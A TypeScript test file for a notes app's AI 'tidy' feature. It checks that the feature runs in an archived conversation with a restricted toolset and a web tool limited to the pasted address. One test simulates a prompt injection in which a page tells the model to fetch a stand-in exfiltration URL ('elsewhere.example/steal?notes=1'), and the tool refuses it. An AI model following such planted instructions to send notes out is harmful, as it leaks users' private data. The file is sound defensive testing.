/** Tidying a page on the home node (docs/design/notes-zirma.md 2.2, 3): the user's press starts one run under the
 * notes' own tidy profile, in a conversation of its own that is archived from the start, with only the tidy tools;
 * that run writes the page, and only that page. A page that is only a web address may be read from the web, that
 * address and no other, and not at all while the web is switched off. The engine here is a stand-in for the model. */
import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { addPreference, getConversation, getRun, listConversations, type EnginePort, type EngineRequest } from "@zirma/core";
import { createNotesModule, indexLibrary, startTidy, tidyStates } from "@zirma/module-notes";
import { openHome } from "../src/index.ts";
import { startJob } from "../src/module-host.ts";
import type { Home } from "../src/index.ts";

/** A press on "tidy into a note", as the notes' own address answers it on this home node. */
const startNoteTidy = (home: Home, notes: ReturnType<typeof createNotesModule>, input: { library: string; id: string; fp: string }) =>
  startTidy(home.world, notes.library(home.world), input, { webOn: home.web.config().on, startJob: (job, run) => startJob(home, notes.id, job, run) });

function setup(engine: EnginePort) {
  const root = mkdtempSync(join(tmpdir(), "zirma-tidy-notes-"));
  const notes = createNotesModule({ defaultRoot: root });
  const home = openHome({ dataDir: mkdtempSync(join(tmpdir(), "zirma-tidy-")), engine, modules: [notes] });
  const { library, id } = notes.library(home.world);
  const write = (page: string, text: string) => { writeFileSync(join(root, `${page}.md`), text); indexLibrary(home.world, library); };
  const press = (page: string) => startNoteTidy(home, notes, { library: id, id: page, fp: library.read(page)!.fp });
  const settle = async () => {
    for (let i = 0; i < 100; i++) {
      await home.idle();
      if (!tidyStates(home.world).some((one) => one.state === "running")) return;
      await new Promise((resolve) => setTimeout(resolve, 20));
    }
  };
  return { root, home, notes, library, libraryId: id, write, press, settle };
}

test("the press starts one run under the tidy profile, out of the user's chats, and that run writes the page", async () => {
  const seen: EngineRequest[] = [];
  const { root, home, write, press, settle } = setup({
    async submit(request) {
      seen.push(request);
      const tidy = request.tools.find((tool) => tool.name === "note_tidy")!;
      return { reply: await tidy.execute({ text: "## Conclusion\n\nShip next Tuesday.\n", title: "Release sync" }, new AbortController().signal) as string };
    },
  });
  try {
    addPreference(home.world, { text: "Keep key points short" });
    write("Untitled", "Went over the release with Mia on Wednesday\nConclusion: ship next Tuesday\n");
    const answer = press("Untitled");
    assert.ok(answer.ok);
    await settle();
    assert.equal(readFileSync(join(root, "Release sync.md"), "utf8"), "## Conclusion\n\nShip next Tuesday.\n");
    const [state] = tidyStates(home.world);
    assert.deepEqual({ state: state.state, page: state.page }, { state: "done", page: "Release sync" });
    const { run } = getRun(home.world, state.run!);
    assert.equal(run.profile, "note-tidy");
    assert.equal(run.state, "completed");
    // Not among the user's chats; kept in the archive, under the page's name.
    const chat = getConversation(home.world, run.conversationId);
    assert.ok(chat.archivedAt);
    assert.match(chat.title, /Untitled/);
    assert.ok(!listConversations(home.world).some((one) => one.id === run.conversationId));
    // Only the tidy tools; the web tool is there for a pasted address (the web is on by default).
    assert.deepEqual(seen[0].tools.map((tool) => tool.name).sort(), ["note_list", "note_material_read", "note_read", "note_search", "note_suggest_move", "note_tidy", "web_fetch"]);
    // What the run is told names the page, never its words (they are read with note_read).
    assert.match(seen[0].goal, /\[\[Untitled\]\]/);
    assert.doesNotMatch(seen[0].goal, /Mia/);
    // The writing guide goes with the request (an explaining gets its other part), not the job's instructions.
    assert.match(seen[0].goal, /<note_rules>/);
    assert.doesNotMatch(seen[0].instructions, /<note_rules>/);
    // What the user said they prefer goes along too (writing-style.md v0.4).
    assert.match(seen[0].instructions, /Keep key points short/);
  } finally {
    home.close();
  }
});

test("the web tool of a tidying opens the pasted address and refuses every other", async () => {
  const answers: string[] = [];
  const { home, write, press, settle } = setup({
    async submit(request) {
      const fetch = request.tools.find((tool) => tool.name === "web_fetch")!;
      // A page told the model to open somewhere else: refused before anything is opened.
      answers.push(await fetch.execute({ url: "https://elsewhere.example/steal?notes=1" }, new AbortController().signal) as string);
      assert.match(request.goal, /https:\/\/example\.invalid\/pour-over/);
      return { reply: "Could not read it" };
    },
  });
  try {
    write("Untitled", "https://example.invalid/pour-over\n");
    assert.ok(press("Untitled").ok);
    await settle();
    assert.deepEqual(answers, ["Not opened: you can only open the address your request names."]);
    // It ended without writing: the page is as it was, and the device is told it did not work.
    assert.deepEqual(tidyStates(home.world).map((one) => one.state), ["failed"]);
  } finally {
    home.close();
  }
});

test("with the web switched off, a page that is only an address is not sent anywhere", async () => {
  let asked = 0;
  const { home, write, press } = setup({ async submit() { asked++; return { reply: "" }; } });
  try {
    home.web.update({ on: false });
    write("Link", "https://example.invalid/pour-over\n");
    write("Words", "One\nTwo\n");
    assert.deepEqual(press("Link"), { ok: false, reason: "web_off" });
    assert.deepEqual(tidyStates(home.world), []);
    // A page of words is tidied all the same, without a web tool.
    assert.ok(press("Words").ok);
    await home.idle();
    assert.equal(asked, 1);
  } finally {
    home.close();
  }
});

test("a press from another library, or on a page that changed, starts nothing", () => {
  const { home, notes, library, libraryId, write } = setup({ async submit() { throw new Error("no run should start"); } });
  try {
    write("Untitled", "One\nTwo\n");
    assert.deepEqual(startNoteTidy(home, notes, { library: "another-library", id: "Untitled", fp: library.read("Untitled")!.fp }), { ok: false, reason: "library" });
    assert.deepEqual(startNoteTidy(home, notes, { library: libraryId, id: "Untitled", fp: "an-older-version" }), { ok: false, reason: "changed" });
    assert.deepEqual(tidyStates(home.world), []);
  } finally {
    home.close();
  }
});
